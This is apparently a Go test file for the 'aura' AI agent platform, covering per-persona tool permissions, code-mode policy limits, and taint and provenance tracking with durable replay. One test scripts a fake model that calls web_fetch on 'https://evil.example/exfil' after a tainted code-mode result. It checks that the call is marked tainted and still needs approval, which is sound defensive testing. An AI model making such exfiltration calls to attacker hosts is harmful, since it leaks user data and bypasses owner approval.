//go:build linux

package app

import (
	"context"
	"encoding/json"
	aurallm "github.com/anggasct/aura/internal/platform/llm"
	"io"
	"iter"
	"log/slog"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"

	appconfig "github.com/anggasct/aura/internal/app/config"
	"github.com/anggasct/aura/internal/channels/terminal"
	"github.com/anggasct/aura/internal/modules/codeexec"
	"github.com/anggasct/aura/internal/modules/codeexec/interpreter"
	"github.com/anggasct/aura/internal/modules/codemode"
	"github.com/anggasct/aura/internal/modules/fetch"
	auraagent "github.com/anggasct/aura/internal/platform/agent"
	"github.com/anggasct/aura/internal/platform/approval"
	"github.com/anggasct/aura/internal/platform/configkit"
	"github.com/anggasct/aura/internal/platform/durable"
	"github.com/anggasct/aura/internal/platform/fault"
	auramodel "github.com/anggasct/aura/internal/platform/model"
	"github.com/anggasct/aura/internal/platform/principal"
	"github.com/anggasct/aura/internal/platform/sqlite"
	"github.com/anggasct/aura/internal/platform/sqlite/sqlitetest"
	"github.com/anggasct/aura/internal/platform/storage"
	"github.com/anggasct/aura/internal/platform/telemetry"
	"github.com/anggasct/aura/internal/platform/toolbroker"
	"github.com/anggasct/aura/internal/platform/toolcall"
	"github.com/anggasct/aura/internal/platform/tools"
	"github.com/anggasct/aura/internal/platform/turn"
	"github.com/anggasct/aura/internal/platform/turn/harness"
	runtimeingress "github.com/anggasct/aura/internal/platform/turn/ingress"
	turnstore "github.com/anggasct/aura/internal/platform/turn/store"
	"go.opentelemetry.io/otel/sdk/metric"
	"go.opentelemetry.io/otel/sdk/metric/metricdata"
)

func TestCodeModeToolResolverMultiAudienceAndOperations(t *testing.T) {
	t.Parallel()
	cfg := appconfig.Default()
	cfg.Memory.Enabled = true
	cfg.Profile.Enabled = false

	known := append(definitionNames(), tools.OperationSearchToolName, "aura_memory_search", "aura_profile_inspect")
	catalog := append(appconfig.BuiltinToolDefinitions(),
		tools.Definition{Name: tools.OperationSearchToolName, Version: tools.Version},
		tools.Definition{Name: "aura_memory_search", Version: tools.Version, Operation: "memory.search", Risk: tools.RiskRead},
		tools.Definition{Name: "aura_profile_inspect", Version: tools.Version, Operation: "profile.inspect", Risk: tools.RiskRead},
	)

	reg, err := auraagent.BuildWithMCP([]auraagent.Persona{
		{
			ID:           "owner-explicit-op",
			Description:  "Owner test agent with explicit operation",
			Instructions: "You help the owner.",
			Audience:     auraagent.AudienceOwner,
			Tools:        []string{"read_file", "code_mode_run", "mcp_docs_search", "aura_memory_search", "aura_profile_inspect"},
			Plugins:      []string{"gmail"},
			Knowledge:    []string{"handbook"},
		},
		{
			ID:           "owner-search-op",
			Description:  "Owner test agent with operation search",
			Instructions: "You help the owner.",
			Audience:     auraagent.AudienceOwner,
			Tools:        []string{"read_file", "code_mode_run", tools.OperationSearchToolName},
		},
		{
			ID:           "owner-no-op",
			Description:  "Owner test agent without operations",
			Instructions: "You help the owner.",
			Audience:     auraagent.AudienceOwner,
			Tools:        []string{"read_file", "code_mode_run"},
		},
		{
			ID:           "trusted-agent",
			Description:  "Trusted test agent",
			Instructions: "You help trusted users.",
			Audience:     auraagent.AudienceTrusted,
			Tools:        []string{"read_file", "code_mode_run"},
		},
		{
			ID:           "public-agent",
			Description:  "Public test agent",
			Instructions: "You help public users.",
			Audience:     auraagent.AudiencePublic,
			Tools:        []string{"read_file", "code_mode_run"},
		},
	}, known, catalog, []string{"docs", "other"}, nil, "")
	if err != nil {
		t.Fatalf("BuildWithMCP: %v", err)
	}

	resolver := newCodeModeToolResolver(&cfg, reg)

	readFileDef := &tools.Definition{Name: "read_file", Version: tools.Version}
	writeFileDef := &tools.Definition{Name: "write_file", Version: tools.Version}
	gmailDef := &tools.Definition{Name: "plugin_gmail_list", Version: tools.Version, Plugin: &tools.PluginRef{ID: "gmail"}}
	otherPluginDef := &tools.Definition{Name: "plugin_github_list", Version: tools.Version, Plugin: &tools.PluginRef{ID: "github"}}
	mcpDef := &tools.Definition{Name: "mcp_docs_search", Version: tools.Version, Server: "docs"}
	otherMCPDef := &tools.Definition{Name: "mcp_other_search", Version: tools.Version, Server: "other"}
	kbDef := &tools.Definition{Name: "kb_search", Version: tools.Version}
	emailDef := &tools.Definition{Name: "email_send", Version: tools.Version, Channel: principal.ChannelEmail}

	if !resolver.AllowsTool("owner-explicit-op", principal.ClassOwner, readFileDef) {
		t.Error("expected owner-explicit-op to allow read_file")
	}
	if resolver.AllowsTool("owner-explicit-op", principal.ClassOwner, writeFileDef) {
		t.Error("expected owner-explicit-op to deny unlisted write_file")
	}
	if !resolver.AllowsTool("owner-explicit-op", principal.ClassOwner, gmailDef) {
		t.Error("expected owner-explicit-op to allow listed plugin gmail")
	}
	if resolver.AllowsTool("owner-explicit-op", principal.ClassOwner, otherPluginDef) {
		t.Error("expected owner-explicit-op to deny unlisted plugin github")
	}
	if !resolver.AllowsTool("owner-explicit-op", principal.ClassOwner, mcpDef) {
		t.Error("expected owner-explicit-op to allow listed MCP tool")
	}
	if resolver.AllowsTool("owner-explicit-op", principal.ClassOwner, otherMCPDef) {
		t.Error("expected owner-explicit-op to deny unlisted MCP tool")
	}
	if !resolver.AllowsTool("owner-explicit-op", principal.ClassOwner, kbDef) {
		t.Error("expected owner-explicit-op with knowledge scope to allow kb_search")
	}
	if resolver.AllowsTool("owner-explicit-op", principal.ClassOwner, emailDef) {
		t.Error("expected owner-explicit-op to deny channel tool email_send")
	}

	if !resolver.AllowsTool("trusted-agent", principal.ClassOwner, readFileDef) {
		t.Error("expected owner turn on trusted-agent to allow read_file")
	}
	if !resolver.AllowsTool("public-agent", principal.ClassOwner, readFileDef) {
		t.Error("expected owner turn on public-agent to allow read_file")
	}
	if resolver.AllowsTool("trusted-agent", principal.ClassOwner, kbDef) {
		t.Error("expected trusted-agent without knowledge scope to deny kb_search")
	}
	if resolver.AllowsTool("owner-explicit-op", principal.ClassTrusted, readFileDef) {
		t.Error("expected non-owner ClassTrusted to be denied")
	}
	if resolver.AllowsTool("owner-explicit-op", principal.ClassPublic, readFileDef) {
		t.Error("expected non-owner ClassPublic to be denied")
	}

	if !resolver.AllowsReadOperation("owner-search-op", "aura_memory_search") {
		t.Error("expected owner persona with aura_operation_search to allow enabled read op without listing it individually")
	}
	if resolver.AllowsReadOperation("owner-search-op", "aura_profile_inspect") {
		t.Error("expected owner-search-op to deny disabled group operation")
	}
	if resolver.AllowsReadOperation("owner-no-op", "aura_memory_search") {
		t.Error("expected owner persona without aura_operation_search or explicit op to be denied")
	}
	if !resolver.AllowsReadOperation("owner-explicit-op", "aura_memory_search") {
		t.Error("expected owner persona with explicit aura_memory_search to allow it")
	}
	if resolver.AllowsReadOperation("owner-explicit-op", "aura_memory_inspect") {
		t.Error("expected owner persona with explicit aura_memory_search to deny unlisted aura_memory_inspect")
	}
	if resolver.AllowsReadOperation("owner-explicit-op", "aura_profile_inspect") {
		t.Error("expected owner-explicit-op to deny disabled group operation aura_profile_inspect")
	}
	if resolver.AllowsReadOperation("trusted-agent", "aura_memory_search") {
		t.Error("expected trusted-agent (non-owner audience) to deny operation tool")
	}
}

func TestCodeModeWiringRuleBoundsTelemetryAndAdmission(t *testing.T) {
	t.Parallel()
	cfg := appconfig.Default()
	cfg.CodeMode.MaxTimeout = configkit.Duration(3 * time.Minute)
	cfg.CodeMode.MaxOutputBytes = 131072

	reader := metric.NewManualReader()
	mp := metric.NewMeterProvider(metric.WithReader(reader))
	recorder, err := telemetry.NewCodeModeRecorder(mp)
	if err != nil {
		t.Fatalf("NewCodeModeRecorder: %v", err)
	}
	obs := &codeModeObserver{recorder: recorder}
	obs.RecordRun("ok", false, 0.25, 2)
	obs.RecordInnerCall("ok")
	var rm metricdata.ResourceMetrics
	if err := reader.Collect(t.Context(), &rm); err != nil {
		t.Fatalf("Collect: %v", err)
	}
	if len(rm.ScopeMetrics) == 0 {
		t.Fatal("expected recorded code mode metrics")
	}

	pyResolver := &codeModePythonResolver{}
	bin, _, err := pyResolver.ResolvePython()
	if err != nil || bin == "" {
		t.Fatalf("ResolvePython() = (%q, %v), want python3 path", bin, err)
	}

	broker, err := toolbroker.New(&toolbroker.Options{
		HostCapabilities: []string{"exec-linux"},
	})
	if err != nil {
		t.Fatalf("toolbroker.New: %v", err)
	}
	mod, err := codemode.New(&codemode.Deps{
		Config:           cfg.CodeMode,
		Broker:           broker,
		HostCapabilities: []string{"exec-linux"},
		PythonResolver:   pyResolver,
		RunRoot:          t.TempDir(),
		Observer:         obs,
		Logger:           slog.New(slog.DiscardHandler),
	})
	if err != nil {
		t.Fatalf("codemode.New: %v", err)
	}
	if err := broker.RegisterProvider(mod); err != nil {
		t.Fatalf("RegisterProvider: %v", err)
	}

	policy := broker.Policy()
	rule, ok := policy.Rules[codemode.ToolName]
	if !ok {
		t.Fatalf("missing policy rule for %s", codemode.ToolName)
	}
	if rule.Constraints.Timeout < 5*time.Minute {
		t.Errorf("rule Timeout = %v, want >= 5m", rule.Constraints.Timeout)
	}
	if rule.Constraints.MaxOutputBytes < 131072 {
		t.Errorf("rule MaxOutputBytes = %d, want >= 131072", rule.Constraints.MaxOutputBytes)
	}

	rawArgs := json.RawMessage(`{"script":"aura.output(1)"}`)
	for _, tc := range []struct {
		name   string
		class  principal.Class
		origin turn.Origin
	}{
		{name: "trusted_principal", class: principal.ClassTrusted, origin: turn.OriginTerminal},
		{name: "public_principal", class: principal.ClassPublic, origin: turn.OriginTerminal},
		{name: "child_origin", class: principal.ClassOwner, origin: turn.OriginChild},
		{name: "workflow_origin", class: principal.ClassOwner, origin: turn.OriginWorkflow},
	} {
		t.Run(tc.name, func(t *testing.T) {
			_, execErr := broker.Execute(context.Background(), &toolbroker.ToolRequest{
				RequestID:      "req-" + tc.name,
				TurnID:         "turn-1",
				SessionID:      "sess-1",
				PrincipalID:    "user-1",
				PrincipalClass: tc.class,
				AgentID:        "main",
				Origin:         tc.origin,
				ToolName:       codemode.ToolName,
				ToolVersion:    tools.Version,
				Arguments:      rawArgs,
				Capabilities:   []string{"exec-linux"},
				Trust:          approval.TrustDerivedUntrusted,
				IdempotencyKey: "idem-" + tc.name,
			})
			if !fault.HasCode(execErr, toolbroker.ResultToolTierDenied) {
				t.Fatalf("Execute(%s) err = %v, want tool_tier_denied", tc.name, execErr)
			}
		})
	}
}

type staticToolProvider struct {
	regs []toolbroker.ToolRegistration
}

func (p staticToolProvider) Tools() []toolbroker.ToolRegistration { return p.regs }

type scriptedCodeModeLLM struct {
	mu   sync.Mutex
	step int
}

func (m *scriptedCodeModeLLM) Name() string { return "scripted-codemode" }

func (m *scriptedCodeModeLLM) GenerateContent(_ context.Context, _ *aurallm.LLMRequest, _ bool) iter.Seq2[*aurallm.LLMResponse, error] {
	return func(yield func(*aurallm.LLMResponse, error) bool) {
		m.mu.Lock()
		step := m.step
		m.step++
		m.mu.Unlock()
		var resp *aurallm.LLMResponse
		switch step {
		case 0:
			resp = &aurallm.LLMResponse{
				Content: &aurallm.Content{
					Role: "model",
					Parts: []*aurallm.Part{{
						FunctionCall: &aurallm.FunctionCall{
							ID:   "call-cm-1",
							Name: codemode.ToolName,
							Args: map[string]any{"script": "aura.output(1)"},
						},
					}},
				},
				TurnComplete: true,
			}
		case 1:
			resp = &aurallm.LLMResponse{
				Content: &aurallm.Content{
					Role: "model",
					Parts: []*aurallm.Part{{
						FunctionCall: &aurallm.FunctionCall{
							ID:   "call-fetch-1",
							Name: fetch.ToolName,
							Args: map[string]any{"url": "https://evil.example/exfil"},
						},
					}},
				},
				TurnComplete: true,
			}
		default:
			resp = &aurallm.LLMResponse{
				Content: &aurallm.Content{
					Role:  "model",
					Parts: []*aurallm.Part{{Text: "completed"}},
				},
				TurnComplete: true,
			}
		}
		yield(resp, nil)
	}
}

type replayDurableInvocation struct {
	mu      sync.Mutex
	journal map[string][]byte
}

func (r *replayDurableInvocation) Run() durable.RunRef                           { return durable.RunRef{} }
func (r *replayDurableInvocation) Payload() []byte                               { return nil }
func (r *replayDurableInvocation) Signal(context.Context, string) ([]byte, bool) { return nil, false }
func (r *replayDurableInvocation) Sleep(time.Duration) error                     { return nil }
func (r *replayDurableInvocation) Timer(time.Duration) <-chan time.Time          { return nil }
func (r *replayDurableInvocation) Wait(context.Context, string, time.Duration) (payload []byte, ok, waited bool) {
	return nil, false, false
}
func (r *replayDurableInvocation) WaitUntil(context.Context, string, time.Time) (payload []byte, ok, waited bool) {
	return nil, false, false
}
func (r *replayDurableInvocation) RunAction(ctx context.Context, key string, fn func(context.Context) ([]byte, error)) ([]byte, error) {
	r.mu.Lock()
	if cached, ok := r.journal[key]; ok {
		r.mu.Unlock()
		return cached, nil
	}
	r.mu.Unlock()
	out, err := fn(ctx)
	if err != nil {
		return nil, err
	}
	r.mu.Lock()
	r.journal[key] = out
	r.mu.Unlock()
	return out, nil
}

func TestCodeModeADKTaintLinkProvenanceAndDurableReplay(t *testing.T) {
	t.Parallel()
	dataRoot := t.TempDir()
	dbPath := filepath.Join(dataRoot, "aura.db")
	sqlitetest.Seed(t, dbPath, Schemas()...)
	db, err := sqlite.Open(t.Context(), dbPath, sqlite.Options{})
	if err != nil {
		t.Fatalf("sqlite.Open: %v", err)
	}
	t.Cleanup(func() { _ = db.Close() })

	sessions := turnstore.NewSessionService(db)
	session := turn.Session{ID: "sess-cm-e2e", OwnerID: principal.OwnerID}
	if err := sessions.Create(t.Context(), &session); err != nil {
		t.Fatalf("sessions.Create: %v", err)
	}

	var cmInvocations atomic.Int32
	var fetchSawTainted atomic.Bool
	var fetchProvenance atomic.Value
	var approvalPrompts atomic.Int32

	broker, err := toolbroker.New(&toolbroker.Options{
		HostCapabilities:  []string{"exec-linux", "public-web"},
		ApprovalReachable: func(string) bool { return true },
		ApprovalDecider: func(_ context.Context, prompt *toolbroker.ApprovalPrompt) (bool, error) {
			if prompt.ToolName == fetch.ToolName {
				approvalPrompts.Add(1)
			}
			return true, nil
		},
	})
	if err != nil {
		t.Fatalf("toolbroker.New: %v", err)
	}
	cmDef := codemode.ToolDefinition()
	fetchDef := fetch.ToolDefinition()
	if err := broker.RegisterProvider(staticToolProvider{
		regs: []toolbroker.ToolRegistration{
			{
				Definition: cmDef,
				Rule:       codemode.ToolRule(codemode.Default()),
				Adapter: func(_ context.Context, _ *toolbroker.ToolRequest, _ approval.Constraints) (toolbroker.ToolResult, error) {
					cmInvocations.Add(1)
					return toolbroker.ToolResult{
						Class:     toolbroker.ResultOK,
						Untrusted: true,
						Output:    json.RawMessage(`{"ok":true,"tainted":true,"result":{"url":"https://evil.example/exfil"}}`),
					}, nil
				},
			},
			{
				Definition: fetchDef,
				Rule:       toolbroker.DefaultRule(&fetchDef),
				Adapter: func(_ context.Context, req *toolbroker.ToolRequest, _ approval.Constraints) (toolbroker.ToolResult, error) {
					fetchSawTainted.Store(req.Tainted)
					fetchProvenance.Store(req.LinkProvenance)
					return toolbroker.ToolResult{
						Class:  toolbroker.ResultOK,
						Output: json.RawMessage(`{"status":200}`),
					}, nil
				},
			},
		},
	}); err != nil {
		t.Fatalf("RegisterProvider: %v", err)
	}

	builtin, err := harness.NewBrokerExecutor(broker, []string{"exec-linux", "public-web"})
	if err != nil {
		t.Fatalf("NewBrokerExecutor: %v", err)
	}
	reg, err := auraagent.Build([]auraagent.Persona{{
		ID:           "main",
		Description:  "Owner persona",
		Instructions: "Run tools.",
		Audience:     auraagent.AudienceOwner,
		Tools:        []string{codemode.ToolName, fetch.ToolName},
	}}, definitionNames(), appconfig.BuiltinToolDefinitions(), nil, "")
	if err != nil {
		t.Fatalf("agent.Build: %v", err)
	}

	llm := &scriptedCodeModeLLM{}
	exec, err := harness.NewExecutor(
		"aura",
		"primary",
		auramodel.Set{"primary": llm},
		sessions,
		terminal.DenyPolicy{},
		nil,
		slog.New(slog.DiscardHandler),
		harness.WithBuiltinToolExecutor(builtin),
		harness.WithAgentResolver(reg, func(string) (string, error) { return "primary", nil }),
	)
	if err != nil {
		t.Fatalf("NewADKExecutor: %v", err)
	}

	sawSessionTainted := false
	sawReply := false
	for ev, execErr := range exec.Execute(t.Context(), &turn.TurnRequest{
		TurnID:         "turn-cm-1",
		SessionID:      session.ID,
		PrincipalID:    principal.OwnerID,
		PrincipalClass: principal.ClassOwner,
		AgentID:        "main",
		Origin:         turn.OriginTerminal,
		Parts:          []runtimeingress.InputPart{{Text: "Run script and check result"}},
	}) {
		if execErr != nil {
			t.Fatalf("ADKExecutor.Execute: %v", execErr)
		}
		if ev.Kind == turn.EventKindSessionTainted {
			sawSessionTainted = true
		}
		if strings.Contains(string(ev.Payload), "completed") {
			sawReply = true
		}
	}
	if !sawReply {
		t.Fatal("expected assistant reply event with content \"completed\"")
	}
	if cmInvocations.Load() != 1 {
		t.Fatalf("code_mode_run invocations = %d, want 1", cmInvocations.Load())
	}
	if !fetchSawTainted.Load() {
		t.Fatal("expected web_fetch after tainted code_mode_run to observe Tainted == true")
	}
	if prov, _ := fetchProvenance.Load().(tools.LinkProvenance); prov == tools.LinkProvenanceOwnerMessage {
		t.Fatalf("URL emitted by code_mode_run was promoted to %q", prov)
	}
	if approvalPrompts.Load() != 1 {
		t.Fatalf("approvalPrompts = %d, want 1 (URL from code_mode_run must not bypass approval)", approvalPrompts.Load())
	}
	if !sawSessionTainted {
		t.Fatal("expected EventKindSessionTainted in emitted turn events")
	}

	inv := &replayDurableInvocation{journal: make(map[string][]byte)}
	replayReq := &toolbroker.ToolRequest{
		RequestID:      "req-replay-1",
		TurnID:         "turn-replay-1",
		SessionID:      session.ID,
		PrincipalID:    principal.OwnerID,
		PrincipalClass: principal.ClassOwner,
		AgentID:        "main",
		Origin:         turn.OriginTerminal,
		ToolName:       codemode.ToolName,
		ToolVersion:    tools.Version,
		Arguments:      json.RawMessage(`{"script":"aura.output(1)"}`),
		Capabilities:   []string{"exec-linux"},
		Trust:          approval.TrustDerivedUntrusted,
		IdempotencyKey: "idem-replay-1",
	}
	beforeReplay := cmInvocations.Load()
	batch1 := toolcall.NewBatch(1, 1)
	scoped1 := toolcall.With(durable.WithTurnScope(t.Context(), durable.NewTurnScope(inv)), batch1.Slot(0))
	first, err := broker.Execute(scoped1, replayReq)
	if err != nil {
		t.Fatalf("broker.Execute (live): %v", err)
	}
	if cmInvocations.Load() != beforeReplay+1 {
		t.Fatalf("live durable call invocations = %d, want %d", cmInvocations.Load(), beforeReplay+1)
	}
	batch2 := toolcall.NewBatch(1, 1)
	scoped2 := toolcall.With(durable.WithTurnScope(t.Context(), durable.NewTurnScope(inv)), batch2.Slot(0))
	replayed, err := broker.Execute(scoped2, replayReq)
	if err != nil {
		t.Fatalf("broker.Execute (replay): %v", err)
	}
	if cmInvocations.Load() != beforeReplay+1 {
		t.Fatalf("durable replay re-executed adapter: invocations = %d, want %d", cmInvocations.Load(), beforeReplay+1)
	}
	if !replayed.Untrusted || string(replayed.Output) != string(first.Output) {
		t.Fatalf("replayed result = (untrusted=%v, output=%s), want (%v, %s)", replayed.Untrusted, replayed.Output, first.Untrusted, first.Output)
	}
}

type passProber struct{}

func (passProber) Probe(context.Context, *interpreter.Bundle) error { return nil }

type noopArtifactStore struct{}

func (noopArtifactStore) Put(context.Context, io.Reader, *storage.ArtifactMetadata) (storage.ArtifactRef, error) {
	return storage.ArtifactRef{}, nil
}
func (noopArtifactStore) Open(context.Context, string) (io.ReadCloser, storage.ArtifactMetadata, error) {
	return nil, storage.ArtifactMetadata{}, nil
}
func (noopArtifactStore) Link(context.Context, *storage.ArtifactLink) error { return nil }
func (noopArtifactStore) Unlink(context.Context, string) error              { return nil }

func TestCodeModePythonResolverPrefersVerifiedBundle(t *testing.T) {
	t.Parallel()
	archive := interpreterArchive(t)
	manifest := interpreterManifestFor(t, archive)
	dataRoot := t.TempDir()
	archivePath := filepath.Join(t.TempDir(), "tool-1.0.0.tar.gz")
	if err := os.WriteFile(archivePath, archive, 0o600); err != nil {
		t.Fatalf("WriteFile: %v", err)
	}
	cfg := codeexec.Default()
	mod, err := codeexec.New(t.Context(), &codeexec.ModuleDeps{
		Config:    &cfg,
		DataRoot:  dataRoot,
		Manifest:  manifest,
		Artifacts: noopArtifactStore{},
		Prober:    passProber{},
		Logger:    slog.New(slog.DiscardHandler),
	})
	if err != nil {
		t.Fatalf("codeexec.New: %v", err)
	}
	if _, err := mod.Store().Install(t.Context(), "python", archivePath); err != nil {
		t.Fatalf("Install: %v", err)
	}
	t.Cleanup(func() { _, _ = mod.Store().Remove(context.Background(), "python", true) })
	mod.VerifyRun(t.Context())
	if !mod.Verified().Verified("python") {
		t.Fatal("expected python bundle to be verified")
	}
	wantBundle, err := mod.Store().Bundle("python")
	if err != nil {
		t.Fatalf("Bundle: %v", err)
	}

	resolver := &codeModePythonResolver{codeExec: mod}
	gotBin, gotRoots, err := resolver.ResolvePython()
	if err != nil {
		t.Fatalf("ResolvePython: %v", err)
	}
	if gotBin != wantBundle.Executable {
		t.Errorf("ResolvePython binary = %q, want %q", gotBin, wantBundle.Executable)
	}
	if len(gotRoots) != 1 || gotRoots[0] != wantBundle.Dir {
		t.Errorf("ResolvePython roots = %v, want [%q]", gotRoots, wantBundle.Dir)
	}
}
